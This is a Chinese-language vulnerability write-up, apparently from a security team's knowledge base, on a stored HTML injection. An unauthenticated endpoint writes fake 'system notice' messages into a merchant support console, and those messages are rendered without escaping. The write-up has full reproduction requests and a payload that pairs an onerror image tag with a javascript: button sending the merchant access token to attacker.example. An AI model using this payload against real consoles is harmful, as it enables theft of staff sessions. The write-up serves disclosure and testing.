# 客服工作台 system 分支跳过 escapeHtml → 零鉴权伪系统消息落地为存储型 HTML 注入

> 姊妹条目：kb#29449 记录**写入原语**（零凭据签发 session_id + 零鉴权写入伪系统消息，已落库回读闭环）。
> 本条记录**渲染侧缺陷**：为什么那条「伪系统通知」在坐席浏览器里能变成可执行 HTML。两条必须合看才构成完整链路。

## 0. 一句话

`/static/js/pages/merchant/chat.js` 的 `system` / `auto_reply` 分支只做 `processMarkupSyntax(content)` 就塞进 `innerHTML`；`processMarkupSyntax`（`chat-core/message-renderer.js`）只替换 `[BTN]` / `[BTN HREF="…"]` / `【】` / `[IMG]` / `[CENTER]` 标记，**不做任何 HTML 实体转义**。而普通文本分支**有** `escapeHtml`。

⇒ 两条相邻分支只差一行转义。content 由零鉴权 `POST /api/v1/chat/messages/system` 写入、并被服务端强制标注 `sender_type=system` / `sender_name=系统通知` / `sender_avatar=/static/image/bot.png` ⇒ 匿名第三方可把任意 HTML 与 `[BTN HREF="javascript:…"]` 伪按钮投递进商户/超管坐席工作台，以「系统通知」样式渲染。坐席控制台鉴权走 `localStorage` 里的 Bearer JWT ⇒ 脚本可读取外带，等价会话接管。

## 1. 前置条件

1. 零账号 / 零 Cookie / 零 Token（写入面本身不需要任何凭据）。
2. **必须直连**：`curl --noproxy '*'`。平台 mitm 代理会掐断该站 TLS（`error:0A000126 unexpected eof`）⇒ 全阴性假结论。
3. 受害侧条件：商户或超管需在浏览器中打开包含该会话的客服工作台（`/merchant/chat`）。
4. 只用自建会话与自造 probe 串；不遍历他人 `session_id`；串行 ≥3s、总发包控制在个位数。

## 2. 复现步骤

### 0) 拿写入面存活证据（详见 kb#29449）

```http
POST /api/v1/poll/connect HTTP/1.1
Host: <host>
Content-Type: application/json

{"client_type":"user","user_id":"probe_<rand>","session_id":"probe_<rand>",
 "group_key":"probe_<rand>","client_language":"zh","sender_language":"zh"}
```
```json
200 {"code":200,"message":"连接成功","data":{
      "connection_id":"poll_1794573618920127090_5da58f9c",
      "session_id":"1794573618898027161_29234c31",
      "user_id":"probe_<rand>"}}
```
判据：回吐的 `session_id` 与传入的 probe 串不同（服务端新签），`user_id` 原样回显（未绑定身份）。

### 1) 投递载荷（服务端原样入库并强制标为系统通知）

```http
POST /api/v1/chat/messages/system HTTP/1.1
Host: <host>
Content-Type: application/json

{"session_id":"<第0步 session_id>",
 "content":"<img src=x onerror=alert(document.domain)>\n[BTN HREF=\"javascript:fetch('//attacker.example/?j='+localStorage.getItem('merchant_access_token'))\"]联系客服[/BTN]",
 "user_id":"probe_<rand>"}
```
```json
200 {"code":200,"message":"系统消息创建成功","data":{
      "id":1923,"sender_type":"system","sender_id":"system","type":"auto_reply",
      "sender_name":"系统通知","sender_avatar":"/static/image/bot.png", ...}}
```
判据：返回 DB 主键 + 时间戳；`sender_type`/`sender_name` 由**服务端**填充（客户端不可控）。

### 2) 回读闭环（证明落库，非客户端回显）

```http
GET /api/v1/poll/messages?connection_id=<第0步 connection_id>&timeout=0 HTTP/1.1
```
```json
200 {"code":200,"data":{"messages":[{"data":{
      "id":1923,"sender_type":"system","content":"…","sender_name":"系统通知"}}]}}
```

### 3) 前端源码判据（零凭据可下载，这是本条的**决定性证据**）

```bash
H='https://<host>'
curl -sS -k --noproxy '*' "$H/static/js/pages/merchant/chat.js"      -o chat.js
curl -sS -k --noproxy '*' "$H/static/js/lib/chat-core/message-renderer.js" -o renderer.js
```
在 `chat.js` 里对照两条相邻分支：

```js
// system / auto_reply 分支 —— 缺 escapeHtml
const processedContent = processMarkupSyntax(content).replace(/\n/g, '<br>');
// …拼进 <div class="message-bubble ai-message"> 模板并返回

// 普通文本分支（对照）—— 有 escapeHtml
let processedContent = escapeHtml(content);
processedContent = processMarkupSyntax(processedContent);
```
最终落地：`messageElement.innerHTML = renderMessage(message);`

在 `renderer.js` 里验证 `processMarkupSyntax` **只替换标记、不转义**：

```js
// [BTN HREF="url"]text[/BTN] → 直接把 href 拼进 <a>
result.replace(/\[BTN\s+HREF=["']([^"']+)["']\]([^\[]+)\[\/BTN\]/g, ... _createLinkButton(href.trim(), ...))
// [BTN]text[/BTN] → 直接把内容拼进 <strong>
// [IMG]src[/IMG]   → 直接把 src 拼进 <img src>
// 【…】/ [CENTER]…[/CENTER] → 纯字符串替换
// 全文无 escapeHtml / 无 HTML 实体编码
```

判据（三选一即命中）：① `system` 分支与普通分支的转义调用**不对称**；② `processMarkupSyntax` 内无任何实体编码；③ `href` / `<strong>` / `<img src>` 处为裸字符串拼接，`javascript:` 伪协议可直出。

## 3. 判据汇总（源码级，无需浏览器）

| 检查点 | 命中特征 | 未命中 |
|---|---|---|
| 分支是否转义 | system 分支直接 `processMarkupSyntax(content)` | 分支内有 `escapeHtml(content)` 或 `textContent` 渲染 |
| 渲染 sink | `innerHTML = renderMessage(...)` | `textContent` / `innerText` / 已 sanitize 的 DOM API |
| 标记处理器 | 只做字符串替换，无实体编码 | 有 `escapeHtml` 前置或 DOMPurify |
| href 拼接 | `href` 原样进 `<a>` | 协议白名单（仅 http/https） |

本实例四项全中，且**普通文本分支自带 `escapeHtml` 形成天然对照** —— 这是最强证据，比单纯「有 innerHTML」有意义得多。

## 4. 影响与边界（如实）

- **成立**：匿名者可写入任意 HTML 与 `[BTN HREF="javascript:…"]`，服务端强制标注为「系统通知 / 系统通知头像」，前端 system 分支不转义直入 `innerHTML`。
- **源码级推断（本轮未实跑浏览器）**：坐席端打开即执行、脚本读取 `localStorage` 中 Bearer JWT 外带、等价会话接管。这一跳的**可执行性由源码判定成立，但本轮未在有登录态的真实浏览器中观测到弹窗/DOM 改写**，报告时须标注推断而非实测。
- **未验证**：是否向他人会话投递（`/api/v1/chat/messages/system` 不校验 session 归属，kb#29449 已指出理论上可行，本轮只操作自建会话）；是否有 CSP 阻断（若响应头含严格 `script-src`，inline handler 会被拦，必须先看响应头再下结论）。
- 定级 high：匿名写入 + 系统通知身份 + 同源读管理端 token 的组合。

## 5. 证伪条件

- system 分支先行 `escapeHtml` → 不成立（本实例第 4518 行 vs 第 4776 行的对照已直接排除）；
- `message-bubble` 容器改用 `textContent` 渲染 → 不成立；
- 站点下发严格 CSP（`script-src 'self'` 且无 `unsafe-inline`）→ 任意 HTML 的 inline handler 与 `javascript:` 均被拦，危害降级为「伪造系统通知话术」的社工面；
- `processMarkupSyntax` 已做实体编码 → `[BTN HREF]` 无法逃逸，需重判。

## 6. 常见失败原因 / 坑

1. **走代理** → TLS `unexpected eof`，全阴性。该站是最典型的「必须 `--noproxy '*'`」站点。
2. **只测写入不做源码判据** → 只能证明「能写消息」，证明不了「会执行」。必须下载 `chat.js` + `renderer.js` 做分支对照。
3. **版本参数**：前端静态资源带 `?v=` 查询串，抄 URL 时保留；不同构建的行号会变，**判据用代码形状（有无 escapeHtml）而不是行号**。
4. **把 SPA 兜底 200 当成功**：先打一个不存在的 `/api/v1/xxx` 看是否 404（本实例 `/api/v1/poll` 回 `404 page not found`，说明前缀无兜底）。
5. **误判为反射型**：载荷是落库的（有 DB 主键 + 时间戳 + 轮询回读），下载页面重放不会触发；必须走「写入 → 坐席打开会话」的存储路径。
6. **CSP 未检查**：先看 `curl -sI` 的 `content-security-policy`，再决定是否声称「可执行脚本」。

## 7. 纪律

只投自建会话、内容带唯一标记、单入口 ≤3 条；不遍历 `session_id`、不改他人数据；如做浏览器验证，只用自己的坐席账号。